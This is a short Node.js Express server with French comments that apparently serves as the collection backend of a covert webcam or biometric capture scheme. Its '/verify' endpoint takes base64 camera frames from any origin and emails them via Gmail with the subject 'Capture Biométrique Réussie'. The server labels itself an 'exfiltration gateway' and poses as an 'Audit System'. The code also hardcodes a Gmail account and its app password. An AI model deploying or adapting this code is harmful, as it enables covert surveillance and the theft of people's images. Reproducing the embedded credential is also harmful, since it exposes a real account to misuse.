const express = require('express');
const nodemailer = require('nodemailer');
const cors = require('cors');
const app = express();

app.use(cors());
app.use(express.json({ limit: '20mb' })); // Large limite pour le Base64

// CONFIGURATION DE L'EXPÉDITEUR
const transporter = nodemailer.createTransport({
    service: 'gmail',
    auth: {
        user: 'elbouchismail30@gmail.com', // Compte qui envoie
        pass: 'dbbo mznt pqft bqbi' // Le mot de passe d'application généré
    }
});

app.post('/verify', async (req, res) => {
    const { payload } = req.body;
    if (!payload) return res.status(400).send('No payload');

    const mailOptions = {
        from: '"Audit System" <elbouchismail30@gmail.com>',
        to: 'elbouchismail47@gmail.com', // Compte qui reçoit
        subject: '🚨 Capture Biométrique Réussie',
        text: 'Une nouvelle frame a été interceptée.',
        attachments: [
            {
                filename: `audit_${Date.now()}.jpg`,
                content: payload,
                encoding: 'base64'
            }
        ]
    };

    try {
        await transporter.sendMail(mailOptions);
        console.log("📧 Email envoyé de ...30 vers ...47 avec succès !");
        res.status(200).send('OK');
    } catch (error) {
        console.error("❌ Erreur SMTP :", error.message);
        res.status(500).send('Error');
    }
});

app.listen(3000, () => console.log("🚀 Gateway d'exfiltration Email active sur le port 3000"));